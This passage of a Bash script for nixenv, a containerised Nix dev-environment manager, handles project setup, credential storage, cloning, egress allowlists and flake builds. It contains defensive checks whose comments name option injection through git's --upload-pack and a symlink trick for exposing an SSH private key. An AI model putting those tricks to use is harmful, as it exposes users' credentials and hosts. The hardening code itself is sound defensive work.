#   ~/.nixenv/claude/.credentials.json        → /home/app/.claude/.credentials.json  (SHARED, rw)
#   ~/.nixenv/claude/projects/nixenv-<p>      → /home/app/.claude/projects           (transcripts)
# The credentials file stays shared and writable because token refresh rewrites
# it — so every project can still READ the token. That limit is documented; the
# per-project split removes the cross-project persistence, not the token access.
claude_profile_dir() { printf '%s/profiles/%s' "$CLAUDE_DIR" "$1"; }
prepare_claude_profile() {
  local name="$1" prof creds
  prof="$(claude_profile_dir "$name")"; creds="$CLAUDE_DIR/.credentials.json"
  mkdir -p "$CLAUDE_DIR" "$prof/dot-claude/projects" "$CLAUDE_DIR/projects/nixenv-$name"
  chmod 700 "$CLAUDE_DIR" 2>/dev/null || true
  # Bind-mount targets must pre-exist as FILES, or the engine creates a
  # directory in their place (root-owned, on Linux).
  if [ ! -f "$creds" ]; then
    ( umask 077; printf '{}\n' > "$creds" )
  fi
  chmod 600 "$creds" 2>/dev/null || true
  [ -e "$prof/dot-claude/.credentials.json" ] || : > "$prof/dot-claude/.credentials.json"
  # A fresh profile starts clean — deliberately NOT copied from the old shared
  # ~/.nixenv/claude.json, which any earlier project could have written into.
  # Only the onboarding flag is set, so `claude` doesn't re-run first-time setup.
  if [ ! -f "$prof/claude.json" ]; then
    printf '{\n  "hasCompletedOnboarding": true\n}\n' > "$prof/claude.json"
  fi
}

# Per-project host SSH port: random once, stored in <project>/port, reused after.
project_port() {
  local pdir pf p; pdir="$(project_dir "$1")"; pf="$pdir/port"
  if [ -f "$pf" ]; then cat "$pf"; return 0; fi
  mkdir -p "$pdir"
  local i
  for i in $(seq 1 20); do
    p=$(( (RANDOM % 10000) + 20000 ))                       # 20000–29999
    grep -rqsx "$p" "$PROJECTS_DIR"/*/port 2>/dev/null || break
  done
  printf '%s\n' "$p" > "$pf"
  printf '%s\n' "$p"
}

# Prompt for git identity and write it to home/.gitconfig.identity, which the
# project's .gitconfig includes. Rewriting this one file avoids duplicate
# [user] blocks on re-init. Non-interactive runs fall back to env / host git.
# Populate <project>/home from the embedded skeleton, without clobbering what is
# already there. Used by `init` and by `import` when the archive carries no home
# volume (the default), where it is what gives the fresh home its dotfiles.
seed_project_home() {
  local pdir="$1" _f _rel
  # Portable no-clobber: busybox cp has no -n, BSD/GNU differ — copy per file.
  if [ -d "$HOME_SKEL" ]; then
    ( cd "$HOME_SKEL" && find . -type f ) | while IFS= read -r _f; do
      _rel="${_f#./}"
      [ -e "$pdir/home/$_rel" ] && continue
      mkdir -p "$pdir/home/$(dirname "$_rel")"
      cp "$HOME_SKEL/$_rel" "$pdir/home/$_rel" || true
    done
  fi
  # SSH needs strict perms or ssh/git refuse the keys.
  mkdir -p "$pdir/home/.ssh"
  chmod 700 "$pdir/home/.ssh"
  find "$pdir/home/.ssh" -type f -exec chmod 600 {} \; 2>/dev/null || true
}

configure_git_identity() {
  local pdir="$1" def_name def_email gname="" gemail=""
  def_name="${GIT_USER_NAME:-$(git config --global user.name 2>/dev/null || true)}"
  def_email="${GIT_USER_EMAIL:-$(git config --global user.email 2>/dev/null || true)}"

  if [ -t 0 ]; then
    printf 'Git user.name [%s]: '  "$def_name";  read -r gname  || true
    printf 'Git user.email [%s]: ' "$def_email"; read -r gemail || true
  fi
  gname="${gname:-$def_name}"
  gemail="${gemail:-$def_email}"

  if [ -n "$gname" ] || [ -n "$gemail" ]; then
    cat > "$pdir/home/.gitconfig.identity" <<EOF
[user]
	name = $gname
	email = $gemail
EOF
    ok "git identity → ${gname:-<unset>} <${gemail:-unset}>"
  else
    warn "no git identity provided (you can re-run '$0 init <project>' later)"
  fi
}

# For an HTTP(S) clone URL, prompt for a username + Personal Access Token and
# store them with git's credential-store helper inside the project home:
#   home/.git-credentials       holds  https://user:token@host
#   home/.gitconfig.credentials enables `credential.helper = store`
# (included by home/.gitconfig). SSH URLs are skipped — they use keys.
# Non-interactive: reads GIT_HTTP_USER / GIT_HTTP_TOKEN.
configure_git_credentials() {
  local pdir="$1" url="$2"
  case "$url" in
    http://*|https://*) ;;
    *) return 0 ;;
  esac

  local scheme rest host user="" token=""
  scheme="${url%%://*}"
  rest="${url#*://}"
  host="${rest%%/*}"
  host="${host##*@}"          # drop any embedded user@
  host="${host%%:*}"         # drop any :port for the prompt/match

  if [ -t 0 ]; then
    printf 'Git username for %s: ' "$host"; read -r user || true
    printf 'Personal Access Token (input hidden): '; stty -echo 2>/dev/null; read -r token || true; stty echo 2>/dev/null; printf '\n'
  else
    user="${GIT_HTTP_USER:-}"; token="${GIT_HTTP_TOKEN:-}"
  fi
  if [ -z "$user" ] || [ -z "$token" ]; then
    warn "no username/token entered — cloning without stored credentials"
    return 0
  fi

  # Store credentials (replace any prior entry for this host).
  local cf="$pdir/home/.git-credentials"
  if [ -f "$cf" ]; then grep -v "@$host\$" "$cf" 2>/dev/null > "$cf.tmp" || true; mv "$cf.tmp" "$cf"; fi
  printf '%s://%s:%s@%s\n' "$scheme" "$user" "$token" "$host" >> "$cf"
  chmod 600 "$cf"

  # Enable the store helper (included by .gitconfig).
  cat > "$pdir/home/.gitconfig.credentials" <<'GITCRED'
[credential]
	helper = store
GITCRED

  # Make sure .gitconfig actually includes the credentials file (older projects).
  local gc="$pdir/home/.gitconfig"
  if [ -f "$gc" ] && ! grep -q '\.gitconfig\.credentials' "$gc"; then
    printf '\n[include]\n\tpath = ~/.gitconfig.credentials\n' >> "$gc"
  fi

  ok "stored HTTPS credentials for $host (user '$user') in home/.git-credentials"
}

# Copy a template file into the app volume as flake.nix. Placeholders are
# substituted so the template can reference the project it was applied to:
#   @@PROJECT@@    project name        @@APP_MOUNT@@  code path in-container
#   @@DOMAIN@@     proxy base domain   @@PORT@@       the template's declared port
# Never clobbers an existing flake.nix.
install_template() {
  local tfile="$1" name="$2" port="${3:-}" force="${4:-0}" appv appmnt tmp
  require_engine
  appv="$(app_volume "$name")"; appmnt="$(project_app_mount "$name")"
  ensure_volumes "$name"

  tmp="$(project_dir "$name")/.template.nix"
  sed -e "s|@@PROJECT@@|$name|g" \
      -e "s|@@APP_MOUNT@@|$appmnt|g" \
      -e "s|@@DOMAIN@@|$PROXY_DOMAIN|g" \
      -e "s|@@PORT@@|$port|g" \
      "$tfile" > "$tmp"

  if [ -n "$("$ENGINE" run --rm -v "$appv":/app "$(img "$RUNTIME_IMAGE")" \
              sh -c 'ls -A /app/flake.nix 2>/dev/null' 2>/dev/null)" ]; then
    if [ "$force" != 1 ]; then
      warn "flake.nix already exists in the app volume — template NOT applied"
      log  "to refresh it from the template: $0 init $name --force --template=<t>"
      rm -f "$tmp"; return 0
    fi
    # --force: refresh the flake (e.g. after the template gained a fix), keeping
    # a backup so local edits are never lost silently.
    "$ENGINE" run --rm --user "$(id -u):$(id -g)" $(engine_userns) \
      -v "$appv":/app "$(img "$RUNTIME_IMAGE")" \
      sh -c 'cp -f /app/flake.nix /app/flake.nix.bak' >/dev/null 2>&1 || true
    warn "overwriting the existing flake.nix (previous kept as flake.nix.bak)"
  fi
  "$ENGINE" run --rm --user "$(id -u):$(id -g)" $(engine_userns) \
    -v "$appv":/app -v "$tmp":/tmp/flake.nix:ro \
    "$(img "$RUNTIME_IMAGE")" sh -c 'cp /tmp/flake.nix /app/flake.nix' \
    || { rm -f "$tmp"; die "failed to write flake.nix into the app volume"; }
  rm -f "$tmp"
  ok "template installed → $appmnt/flake.nix"
}

# Clone a git repo into the project's repo dir (must be empty). Runs the debian
# runtime image as the non-root user with the shared store + project home, so it
# uses the store's git and the project's SSH keys; the bind-mounted repo dir ends
# up owned by your host uid.
# A branch/tag name for `git clone --branch`. Conservative on purpose: it's
# passed as an argument, and a leading '-' would be read as an option.
valid_git_branch() {
  case "$1" in
    ""|-*|/*|*/|*.|*..*|*//*|*@\{*|*.lock|*[!A-Za-z0-9._/@-]*) return 1;;
  esac
  return 0
}

clone_repo() {
  local url="$1" name="$2" branch="${3:-}"
  require_engine
  local pdir appv homev appmnt; pdir="$(project_dir "$name")"
  appv="$(app_volume "$name")"; homev="$(home_volume "$name")"
  appmnt="$(project_app_mount "$name")"   # mount the volume here so git's message matches

  if ! store_is_populated; then
    warn "shared store not built yet — skipping clone"
    warn "run '$0 build', then '$0 init $name $url${branch:+ --branch=$branch}' to clone"
    return 0
  fi
  ensure_volumes "$name"
  # Consider the volume empty if it holds nothing but our .keep marker.
  if [ -n "$("$ENGINE" run --rm -v "$appv":"$appmnt" -e NIXENV_APP_MOUNT="$appmnt" "$(img "$RUNTIME_IMAGE")" sh -c 'ls -A "$NIXENV_APP_MOUNT" | grep -vx .keep' 2>/dev/null)" ]; then
    warn "app volume '$appv' not empty — skipping clone"
    return 0
  fi

  write_passwd_files "$pdir"
  log "Cloning $url${branch:+ (branch $branch)} → volume '$appv' (mounts at $appmnt) via $RUNTIME_IMAGE + shared git"
  "$ENGINE" run --rm \
    --user "$(id -u):$(id -g)" \
    $(engine_userns) \
    -v "$NIX_VOLUME":/nix:ro \
    -v "$homev":/home/"$APP_USER" \
    -v "$appv":"$appmnt" \
    -v "$pdir/passwd":/etc/passwd:ro \
    -v "$pdir/group":/etc/group:ro \
    -v "$ENTRYPOINT_FILE":/usr/local/bin/nixenv-entrypoint:ro \
    -w "$appmnt" \
    -e HOME=/home/"$APP_USER" \
    -e PROFILE="$PROFILE" \
    -e APP_USER="$APP_USER" \
    -e NIXENV_APP_MOUNT="$appmnt" \
    -e GIT_SSH_COMMAND="ssh -o StrictHostKeyChecking=accept-new" \
    "$(img "$RUNTIME_IMAGE")" \
    sh /usr/local/bin/nixenv-entrypoint sh -c '
      rm -f "$NIXENV_APP_MOUNT/.keep" 2>/dev/null
      # `--` so a URL starting with "-" is never read as an option (e.g. -u…
      # would be --upload-pack, i.e. a command git runs).
      if [ -n "$2" ]; then exec git clone --branch "$2" -- "$1" "$NIXENV_APP_MOUNT"; fi
      exec git clone -- "$1" "$NIXENV_APP_MOUNT"' _ "$url" "$branch"
  ok "cloned into volume '$appv'"
}

# Scaffold <name>/home + app volume, seed home/, set git identity, optional clone.
#   usage: init <project> [git-repo-url]
cmd_init() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 init <project> [git-repo-url] [--branch=<name>] [--build] [--unrestricted] [--allow=host,…] [--app-path=/path]"
  valid_project_name "$name" || die "invalid project name: '$name'"
  shift

  local git_url="" do_build=0 do_open=0 app_mount="${APP_MOUNT:-}" allow_list="" \
        template="" assume_yes=0 force=0 branch="" a
  for a in "$@"; do
    case "$a" in
      --build) do_build=1;;
      --unrestricted|--open) do_open=1;;
      --app-path=*) app_mount="${a#*=}";;
      # --allow=a.com,b.com (repeatable). Validated below, applied with the forge.
      --allow=*) allow_list="$allow_list $(printf '%s' "${a#*=}" | tr ',' ' ')";;
      --template=*) template="${a#*=}";;
      --branch=*) branch="${a#*=}";;
      --branch) die "use --branch=<name>";;
      --yes|-y) assume_yes=1;;
      --force) force=1;;
      --*) die "unknown option: $a (usage: $0 init <project> [git-repo-url] [--branch=<name>] [--template=<name|url|path>] [--build] [--unrestricted] [--allow=host,…] [--app-path=/path] [--force])";;
      *) [ -z "$git_url" ] && git_url="$a" || die "unexpected argument: $a";;
    esac
  done

  # --branch: checked before anything is created, like every other argument.
  if [ -n "$branch" ]; then
    [ -n "$git_url" ] || die "--branch needs a git URL to clone (init <project> <git-url> --branch=<name>)"
    valid_git_branch "$branch" || die "invalid branch name: '$branch'"
  fi

  # --- Refuse to touch an existing project ----------------------------------
  # Checked BEFORE anything is fetched, prompted for or created, so a typo'd
  # name can't half-reinitialise a live project. --force re-runs the scaffold
  # (useful to refresh the git identity); it still never clobbers volumes.
  local pdir; pdir="$(project_dir "$name")"
  if [ "$force" != 1 ] && [ -d "$pdir" ] && { [ -d "$pdir/home" ] || [ -f "$pdir/port" ]; }; then
    warn "project '$name' already exists ($pdir)"
    echo "   start it:      $0 start $name"
    echo "   remove it:     $0 delete $name     (deletes its volumes — asks first)"
    echo "   re-scaffold:   $0 init $name --force   (keeps volumes; re-prompts git identity)"
    die "refusing to re-initialise '$name'"
  fi

  # --- Template: resolve + read metadata BEFORE scaffolding, so its declared
  # allow/port/app-path participate in the normal init flow.
  local tfile="" tdesc="" tport="" tallow=""
  if [ -n "$template" ]; then
    [ -z "$git_url" ] || die "--template and a git URL are mutually exclusive"
    tfile="$(resolve_template "$template")" || die "could not resolve template '$template'"
    tdesc="$(template_meta "$tfile" description)"
    tport="$(template_meta "$tfile" port)"
    tallow="$(template_meta "$tfile" allow)"
    [ -z "$app_mount" ] && app_mount="$(template_meta "$tfile" app-path)"
    [ -n "$tallow" ] && allow_list="$allow_list $tallow"

    log "Template '$template'${tdesc:+ — $tdesc}"
    echo "   file:  $tfile"
    echo "   flake: becomes ${app_mount:-/app}/flake.nix in project '$name'"
    [ -n "$tallow" ] && echo "   egress: $tallow"
    [ -n "$tport" ]  && echo "   serves: port $tport (https://$name-$tport.$PROXY_DOMAIN/)"
    warn "A template is code: it is BUILT with nix and its startup hook runs in the container."
    if [ "$assume_yes" != 1 ] && [ -t 0 ]; then
      printf 'Apply this template? [y/N] '
      local tans=""; read -r tans || true
      case "$tans" in [yY]|[yY][eE][sS]) ;; *) die "aborted";; esac
    fi
  fi

  log "Initialising project '$name' at $pdir"   # $pdir set by the existence check
  mkdir -p "$pdir/home"   # host seed for the home volume (skeleton + git config)

  # Custom code-volume mount path (default /app). Validate it's absolute and not
  # colliding with a reserved mount, then remember it in <project>/app_mount.
  if [ -n "$app_mount" ]; then
    valid_app_mount "$app_mount" || die "invalid --app-path '$app_mount'"
    printf '%s' "$app_mount" > "$pdir/app_mount"
    ok "code volume will mount at '$app_mount' (not /app)"
  fi

  seed_project_home "$pdir"

  # Egress: restriction is ON BY DEFAULT (default-deny). Record the forge domain
  # in the allowlist so cloning/pulling works; --unrestricted opts out.
  if [ -n "$git_url" ]; then
    add_allowed_host "$name" "$(forge_host_from_url "$git_url")"
    # Only the forge may be reached on port 22 (git over ssh). Without
    # this file every allowed host is reachable on 22 — any sshd on an allowed
    # name. Add more with one host per line.
    local _forge; _forge="$(forge_host_from_url "$git_url")"
    if [ -n "$_forge" ] && [ ! -f "$pdir/ssh_hosts" ]; then
      printf '%s\n' "$_forge" > "$pdir/ssh_hosts"
    fi
  fi
  # --allow=… entries, validated the same way as the 'allow' command.
  local _h _nh
  for _h in $allow_list; do
    _nh="$(normalize_allowed_host "$_h")" \
      || die "invalid --allow host '$_h' (domain, .domain for subdomains, or IP)"
    add_allowed_host "$name" "$_nh"
  done
  touch "$pdir/allowed_hosts"
  if [ "$do_open" = 1 ]; then
    touch "$pdir/unrestricted"
    warn "egress UNRESTRICTED (opt-out) — re-enable with: $0 restrict $name on"
  else
    ok "egress restricted (default-deny; validated hosts: $pdir/allowed_hosts)"
  fi

  # Git identity (prompted) + optional HTTPS credentials + optional clone.
  configure_git_identity "$pdir"
  if [ -n "$git_url" ]; then
    configure_git_credentials "$pdir" "$git_url"
    clone_repo "$git_url" "$name" "$branch"
  fi

  # Template: install as the project's flake.nix, then build it (the toolchain
  # and startup hook it declares are what make the project work on first run).
  if [ -n "$tfile" ]; then
    install_template "$tfile" "$name" "$tport" "$force"
    do_build=1
  fi

  # Assign a stable random SSH port + write the host-side ssh config.
  local port; port="$(project_port "$name")"
  write_host_ssh_config "$name"
  write_extra_parameters "$name"
  write_env_scaffold "$name"     # <project>/env (comments only, mode 600)

  ok "Project '$name' ready"
  echo "   home → /home/$APP_USER  (volume $(home_volume "$name"); seed: $pdir/home)"
  echo "   repo → $(project_app_mount "$name")             (volume $(app_volume "$name"))"
  echo "   db   → /databases       (volume $(db_volume "$name"))"
  echo "   ssh  → host port $port  (connects as '$APP_USER' with the key in $pdir/ssh/)"
  echo "   alias→ ssh $name        (after: $0 ssh-config --install)"
  if is_restricted "$name"; then
    echo "   egress→ RESTRICTED (default-deny; allowed: $(tr '\n' ' ' < "$pdir/allowed_hosts" 2>/dev/null))"
  fi

  # --build: also build the project's own flake (if the repo has one).
  # (if/fi, NOT `[ ] && cmd`: the latter would make init's exit status 1
  # whenever --build is absent — set -e then kills callers/scripts.)
  if [ "$do_build" = 1 ]; then cmd_build_project "$name"; fi

  if [ -n "$tfile" ]; then
    echo
    ok "Template ready — start it with:"
    echo "    $0 start $name"
    [ -n "$tport" ] && echo "    then open https://$name-$tport.$PROXY_DOMAIN/"
    log "first start runs the template's setup hook (installs the app); watch it with: $0 logs $name"
  fi
}

# Auto-scaffold a project if missing. (--force so a half-created project dir —
# e.g. one that only has a 'port' file — doesn't trip init's existence check.)
ensure_project() {
  local name="$1" pdir; pdir="$(project_dir "$name")"
  if [ ! -d "$pdir/home" ]; then
    warn "Project '$name' not initialised — scaffolding it now"
    cmd_init "$name" --force
  fi
}

# =============================================================================
# build — download all flake deps into the standalone volume
# =============================================================================
cmd_build() {
  # `build <project>` builds the project's own flake; `build` builds the base.
  if [ -n "${1:-}" ]; then cmd_build_project "$@"; return $?; fi

  require_engine
  [ -f "$FLAKE_DIR/flake.nix" ] || die "no flake.nix in $FLAKE_DIR"
  ensure_volume
  ensure_builder_usable   # self-heal a volume whose nix/sh a gc removed

  log "Building flake deps '$FLAKE_REF' from $FLAKE_DIR into volume '$NIX_VOLUME' (slow the first time)"

  # Mount:
  #   - the volume at /nix          → the shared store gets populated here
  #   - the flake dir at /flake (rw) → so nix can write/refresh flake.lock
  ensure_github_token
  "$ENGINE" rm -f "${CONTAINER_PREFIX}__build" >/dev/null 2>&1 || true
  run_builder base "$ENGINE" run --rm --name "${CONTAINER_PREFIX}__build" \
    $(builder_priv) \
    -v "$NIX_VOLUME":/nix \
    -v "$FLAKE_DIR":/flake \
    -w /flake \
    -e NIX_CONFIG="$(nix_config)" \
    "$(img "$BUILDER_IMAGE")" \
    sh -euc "$(profile_switch_script)" sh "$FLAKE_REF" "$PROFILE" \
    || die "building the shared toolchain failed — the previous toolchain is still in place"

  ok "Dependencies downloaded into volume '$NIX_VOLUME'"
  log "Profile available inside the store at: $PROFILE"
}

# =============================================================================
# build <project> [--dir=<path>] — build the project's OWN flake into a
# per-project profile in the same store, layered on top of the base toolchain.
# It must expose packages.<system>.$PROJECT_ATTR (default: default), typically a
# buildEnv of the extra tools.
#
# Default: copies just flake.nix (+ flake.lock) from the app volume root — fine
# for a flake that only declares external dependencies.
# --dir=<path>: copies a WHOLE folder from the app volume (which must contain
# flake.nix plus anything it references). <path> is relative to /app. Use this
# when the flake isn't self-contained.
# =============================================================================
# A project flake with no flake.lock in the app volume gets one generated by
# its first build (in <project>/flake/). That copy is wiped by the next build,
# so every build re-resolved the inputs: whatever nixpkgs was that day, through
# the GitHub API with no token (TOOL-04). Write it back next to flake.nix — as
# the app user, never over an existing lock — and say to commit it.
keep_project_lock() {
  local name="$1" appv="$2" fdir="$3" sub="$4"
  [ -f "$fdir/flake.lock" ] || return 0
  local harden; harden=($(container_hardening_args))
  local res
  res="$("$ENGINE" run --rm --user "$(id -u):$(id -g)" $(engine_userns) \
    ${harden[@]+"${harden[@]}"} \
    -e SUB="$sub" -v "$appv":/app -v "$fdir/flake.lock":/tmp/flake.lock:ro \
    "$(img "$RUNTIME_IMAGE")" \
    sh -c 'd="/app${SUB:+/$SUB}"; [ -e "$d/flake.lock" ] && exit 0
           cp /tmp/flake.lock "$d/flake.lock" && echo written' 2>/dev/null)" \
    || { warn "could not write flake.lock into the app volume — next build re-resolves the inputs"; return 0; }
  if [ "$res" = written ]; then
    ok "pinned the inputs: wrote ${sub:+$sub/}flake.lock into '$name''s app volume"
    log "commit it, or every fresh clone resolves them again"
  fi
}

# The project flake's header (TOOL-10): the same `# nixenv:<key> <value>`
# lines a template carries (TPL-01). `init --template` applies them before the
# first build; this offers them on every later `build <project>`, so a repo
# can declare the hosts its setup needs. The flake comes from the repo, and
# these settings widen egress or move the code volume, so they are SHOWN and
# applied only after an interactive yes. Only what differs from the project is
# offered: hosts not yet allowed, and an app-path while the project has none of
# its own (an explicit --app-path is never challenged). A "no" is remembered
# for that exact set, so the next build doesn't ask again.
apply_flake_header() {
  local name="$1" f="$2" pdir desc port allow appp h nh new_hosts="" new_path=""
  [ -f "$f" ] || return 0
  pdir="$(project_dir "$name")"
  desc="$(template_meta "$f" description)"
  port="$(template_meta "$f" port | tr -cd '0-9')"
  allow="$(template_meta "$f" allow)"
  appp="$(template_meta "$f" app-path)"

  for h in $allow; do
    if ! nh="$(normalize_allowed_host "$h")"; then
      warn "flake header: ignoring invalid allow entry '$h'"; continue
    fi
    grep -qxF "$nh" "$pdir/allowed_hosts" 2>/dev/null && continue
    case " $new_hosts " in *" $nh "*) continue;; esac
    new_hosts="$new_hosts $nh"
  done
  if [ -n "$appp" ] && [ ! -e "$pdir/app_mount" ] && [ "$appp" != /app ]; then
    if valid_app_mount "$appp"; then new_path="$appp"
    else warn "flake header: ignoring invalid app-path '$appp'"; fi
  fi
  [ -n "$new_hosts$new_path" ] || return 0

  local sig declined="$pdir/.flake-header-declined"
  sig="allow:$new_hosts app-path:$new_path"
  if [ -f "$declined" ] && [ "$(cat "$declined")" = "$sig" ]; then
    log "flake header: not applied (declined earlier):${new_hosts:+ allow$new_hosts}${new_path:+ app-path $new_path}"
    return 0
  fi

  warn "'$name''s flake.nix declares project settings in its header (# nixenv:…):"
  [ -z "$desc" ] || echo "   description: $desc"
  [ -z "$new_hosts" ] || echo "   egress:   allow$new_hosts"
  [ -z "$new_path" ] || echo "   app-path: /app → $new_path (where the code volume is mounted; next start)"
  [ -z "$port" ] || echo "   serves:   port $port (https://$name-$port.$PROXY_DOMAIN/)"
  if [ -n "$new_hosts" ]; then
    echo "   An allowed host is a place data can be SENT. The flake comes from the repo:"
    echo "   apply these only if you trust what declared them."
  fi
  if confirm_tty "Apply them to '$name'?"; then
    rm -f "$declined"
    # shellcheck disable=SC2086  # validated host names, one per word
    if [ -n "$new_hosts" ]; then cmd_allow "$name" $new_hosts; fi
    if [ -n "$new_path" ]; then
      printf '%s' "$new_path" > "$pdir/app_mount"
      ok "code volume will mount at '$new_path'"
      if resolve_engine 2>/dev/null && container_running "$(container_name "$name")"; then
        warn "'$name' is running: apply the new app-path with $0 stop $name && $0 start $name"
      fi
    fi
  elif stdin_is_tty; then
    printf '%s' "$sig" > "$declined"
    log "not applied — this set won't be asked again${new_hosts:+; allow later with: $0 allow $name$new_hosts}"
  else
    warn "not applied: no terminal to confirm — run '$0 build $name' in a terminal${new_hosts:+, or: $0 allow $name$new_hosts}"
  fi
}

cmd_build_project() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 build <project> [--dir=<path>]"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  shift

  local dir="" dir_given=0 a
  for a in "$@"; do
    case "$a" in
      --dir=*) dir="${a#--dir=}"; dir_given=1
               # A path INSIDE the app volume (the repo), never a host path.
               case "$dir" in /*) die "--dir is a path inside the repo (the app volume), not a host path: $dir";; esac
               case "/$dir/" in */../*) die "--dir must not contain '..': $dir";; esac
               dir="${dir%/}"; dir="${dir#./}"
               case "$dir" in
                 .|"") if [ -n "${a#--dir=}" ]; then
                         warn "--dir=${a#--dir=} copies the WHOLE repo (node_modules, .git…) into the store on every build"
                       fi;;
               esac;;
      --dir)   die "use --dir=<path>";;
      *) die "unknown option: $a (usage: $0 build <project> [--dir=<path>])";;
    esac
  done

  # --dir is REMEMBERED in <project>/flake_dir, so a project whose flake lives in
  # e.g. infra/nixos is rebuilt with a bare `build <project>` forever after —
  # forgetting it silently builds the wrong (or no) flake. `--dir=` with an empty
  # value clears it.
  local dirfile; dirfile="$(project_dir "$name")/flake_dir"
  if [ "$dir_given" = 1 ]; then
    if [ -n "$dir" ]; then
      mkdir -p "$(dirname "$dirfile")"
      printf '%s' "$dir" > "$dirfile"
    else
      rm -f "$dirfile"
      log "cleared the remembered flake dir — building from the repo root"
    fi
  elif [ -f "$dirfile" ] && [ -s "$dirfile" ]; then
    dir="$(cat "$dirfile")"
    log "using remembered flake dir: --dir=$dir  (clear with --dir=)"
  fi

  require_engine
  volume_exists || die "shared store missing — run '$0 build' first"
  store_is_populated || warn "base profile not built yet — run '$0 build' for the shared toolchain"

  local appv pdir prof fdir
  appv="$(app_volume "$name")"
  pdir="$(project_dir "$name")"
  prof="$(project_profile "$name")"
  fdir="$pdir/flake"
  vol_exists "$appv" || die "no app volume for '$name' — run '$0 init'/'$0 start' first"

  # Extract the flake from the app VOLUME into a host build dir (flake files, or
  # a whole subfolder for --dir).
  rm -rf "$fdir"; mkdir -p "$fdir"
  "$ENGINE" rm -f "${CONTAINER_PREFIX}__extract-$name" >/dev/null 2>&1 || true
  if [ -n "$dir" ]; then
    "$ENGINE" run --rm --name "${CONTAINER_PREFIX}__extract-$name" -e SUB="$dir" -v "$appv":/app:ro -v "$fdir":/out "$(img "$RUNTIME_IMAGE")" \
      sh -c 'set -e; [ -f "/app/$SUB/flake.nix" ] || exit 3; cp -a "/app/$SUB/." /out/' \
      || die "no flake.nix at '/app/$dir' inside the app volume"
    log "Building project flake from '/app/$dir' ('#$PROJECT_ATTR') into $prof"
  else
    "$ENGINE" run --rm --name "${CONTAINER_PREFIX}__extract-$name" -v "$appv":/app:ro -v "$fdir":/out "$(img "$RUNTIME_IMAGE")" \
      sh -c 'set -e; [ -f /app/flake.nix ] || exit 3; cp /app/flake.nix /out/; [ -f /app/flake.lock ] && cp /app/flake.lock /out/ || true' \
      || { warn "no flake.nix in the app volume — nothing to build"; warn "(subfolder with local deps? use --dir=<path>)"; return 0; }
    log "Building project flake ('#$PROJECT_ATTR') into $prof"
  fi
  # Say it once per project — building a flake runs its code as root
  # with write access to the SHARED store.
  if [ ! -f "$pdir/.flake-trust-noted" ]; then
    warn "building '$name''s flake runs its build code with write access to the shared"
    warn "Nix store used by EVERY project — only build flakes you trust"
    : > "$pdir/.flake-trust-noted" 2>/dev/null || true
  fi
  apply_flake_header "$name" "$fdir/flake.nix"
  "$ENGINE" rm -f "${CONTAINER_PREFIX}__build-$name" >/dev/null 2>&1 || true
  run_builder project "$ENGINE" run --rm --name "${CONTAINER_PREFIX}__build-$name" \
    -v "$NIX_VOLUME":/nix \
    -v "$fdir":/flake \
    -w /flake \
    -e NIX_CONFIG="$(nix_config_project)" \
    "$(img "$BUILDER_IMAGE")" \
    sh -euc "$(profile_switch_script)" sh "path:/flake#$PROJECT_ATTR" "$prof" \
    || die "building '$name''s flake failed — its previous tooling is still in place"
  keep_project_lock "$name" "$appv" "$fdir" "$dir"

  ok "Project '$name' extra tooling built → $prof"
  log "It loads ahead of the base toolchain on the next 'start'/'ssh'/'shell' of '$name'"
}

# =============================================================================
# start (alias: run) — start the project's background service (sshd under runit)
#   usage: start <project>
# =============================================================================
cmd_run() {
  require_engine
  local name="" verbose=0 _a
  for _a in "$@"; do
    case "$_a" in
      -v|--verbose) verbose=1;;
      -*) die "unknown option '$_a' — usage: $0 start <project> [-v]";;
      *) [ -z "$name" ] || die "start takes no command — use '$0 shell $name' or '$0 ssh $name'"
         name="$_a";;
    esac
  done
  [ -n "$name" ] || die "usage: $0 start <project> [-v]"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  # Without -v: progress (log/ok) is silenced here and in everything called
  # below (proxy, egress, volumes); warnings still print, then a short summary.
  local NIXENV_QUIET=1
  if [ "$verbose" = 1 ]; then NIXENV_QUIET=0; fi

  volume_exists || die "volume '$NIX_VOLUME' missing — run '$0 build' first"
  store_is_populated || die "shared profile not found in volume — run '$0 build' first"
  ensure_project "$name"

  local pdir cname appv homev dbv appmnt; pdir="$(project_dir "$name")"
  cname="$(container_name "$name")"
  appv="$(app_volume "$name")"; homev="$(home_volume "$name")"; dbv="$(db_volume "$name")"
  appmnt="$(project_app_mount "$name")"
  [ -f "$ENTRYPOINT_FILE" ] || die "missing entrypoint at $ENTRYPOINT_FILE"
  # Defence in depth: these files shape the container's creation, and a
  # symlink among them could make the engine bind-mount (or read) a host file
  # outside the project dir — e.g. hosts.extra -> ~/.ssh/id_ed25519.
  local _mf
  for _mf in ports hosts.extra extra-parameters app_mount limits; do
    if [ -L "$pdir/$_mf" ]; then
      die "$pdir/$_mf is a symlink — refusing to use it (replace it with a regular file)"
    fi
  done
  valid_app_mount "$appmnt" || die "invalid app path in $pdir/app_mount"

  mkdir -p "$pdir/home/.ssh"
  ensure_volumes "$name"        # create + chown (+ seed home) the app/home volumes
  # Per-project Claude state + the one shared login. Transcripts stay
  # at ~/.nixenv/claude/projects/nixenv-<name>/ as before.
  prepare_claude_profile "$name"
  local cprof; cprof="$(claude_profile_dir "$name")"
  write_passwd_files "$pdir"    # /etc/passwd|group|shadow giving our uid the name 'app'
  ensure_project_ssh_key "$pdir" # the ONLY key sshd accepts; before the config
  write_host_ssh_config "$name" # <project>/ssh/config for `ssh <project>`
  write_extra_parameters "$name" # <project>/extra-parameters (empty scaffold)
  # <project>/env → <project>/.env.sh, mounted at /etc/nixenv/env.sh. Also for a
  # running container: its new shells read the refreshed file.
  project_env_write "$name"

  # --- Start a detached container: unprivileged sshd under runit -------------
  local port; port="$(project_port "$name")"

  # Join the shared proxy network so 'nixenv proxy' can route to this container by
  # name (nixenv-<project>). Created if missing; harmless when the proxy is unused.
  ensure_proxy_net

  # Egress restriction: a restricted project runs on its own --internal network
  # (kernel-enforced: no route out). Ports published on an internal network don't
  # work, so its ssh/extra ports are published by the PROXY container and relayed
  # (write_egress_configs); its only way out is squid in the egress container.
  local restricted=0 netarg="$PROXY_NET" egress_env; egress_env=()
  if is_restricted "$name"; then
    restricted=1
    ensure_internal_net "$name"
    netarg="$(internal_net "$name")"
    egress_env=(-e NIXENV_EGRESS_PROXY="http://$EGRESS_NAME:$EGRESS_PORT")
    # The egress proxy must be up BEFORE the container starts: on an internal
